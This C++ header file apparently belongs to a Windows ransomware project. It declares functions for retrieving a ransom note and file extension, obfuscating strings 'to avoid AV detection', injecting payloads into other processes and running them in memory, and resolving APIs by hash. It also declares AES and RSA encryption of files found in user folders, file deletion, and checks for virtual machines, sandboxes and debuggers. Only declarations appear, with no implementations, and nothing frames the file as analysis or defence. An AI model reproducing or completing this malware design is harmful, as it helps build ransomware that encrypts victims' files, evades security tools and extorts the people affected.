#ifndef CRYPTO_UTILS_H
#define CRYPTO_UTILS_H

#include <string>
#include <vector>
#include <windows.h>

// Obfuscated strings to avoid AV detection
namespace ObfStr {
    std::string deobfuscate(const char* data, size_t len);
    std::string getExtension();
    std::string getRansomNote();
    
    // Advanced obfuscation for critical strings
    std::string decryptString(const unsigned char* encrypted, size_t len, unsigned char key);
    void encryptStringArray(const char* plain, unsigned char* out, size_t len, unsigned char key);
}

// Process injection
namespace Injection {
    bool injectIntoProcess(const char* processName, LPVOID payload, SIZE_T payloadSize);
    DWORD findProcessId(const char* processName);
    bool executePayloadInMemory(LPVOID payload, SIZE_T payloadSize);
}

// API obfuscation
namespace APIObf {
    FARPROC resolveAPI(const char* moduleName, DWORD functionHash);
    DWORD hashString(const char* str);
}

// Crypto operations
namespace Crypto {
    // Generate random bytes
    bool generateRandomBytes(unsigned char* buffer, size_t length);
    
    // AES encryption/decryption
    bool encryptAES(const std::vector<unsigned char>& plaintext,
                   const unsigned char* key,
                   const unsigned char* iv,
                   std::vector<unsigned char>& ciphertext);
    
    bool decryptAES(const std::vector<unsigned char>& ciphertext,
                   const unsigned char* key,
                   const unsigned char* iv,
                   std::vector<unsigned char>& plaintext);
    
    // RSA operations
    bool encryptRSA(const unsigned char* data, size_t dataLen,
                   const char* publicKey,
                   std::vector<unsigned char>& encrypted);
    
    bool decryptRSA(const unsigned char* encrypted, size_t encLen,
                   const char* privateKey,
                   std::vector<unsigned char>& decrypted);
    
    // Base64 encoding/decoding
    std::string base64Encode(const unsigned char* data, size_t len);
    std::vector<unsigned char> base64Decode(const std::string& encoded);
}

// File operations
namespace FileOps {
    bool readFile(const std::string& path, std::vector<unsigned char>& data);
    bool writeFile(const std::string& path, const std::vector<unsigned char>& data);
    bool deleteFile(const std::string& path);
    bool fileExists(const std::string& path);
    std::string getDesktopPath();
    std::vector<std::string> getUserFolders();
    void findFiles(const std::string& directory, 
                   const std::vector<std::string>& extensions,
                   std::vector<std::string>& files);
}

// Anti-detection
namespace AntiDetect {
    bool isVirtualMachine();
    bool isSandbox();
    void delayExecution(int seconds);
    bool isDebuggerPresent();
    
    // Advanced anti-detection
    bool checkCPUCount();
    bool checkDiskSize();
    bool checkMouseMovement();
    bool checkProcesses();
    bool advancedEnvironmentCheck();
}

#endif // CRYPTO_UTILS_H
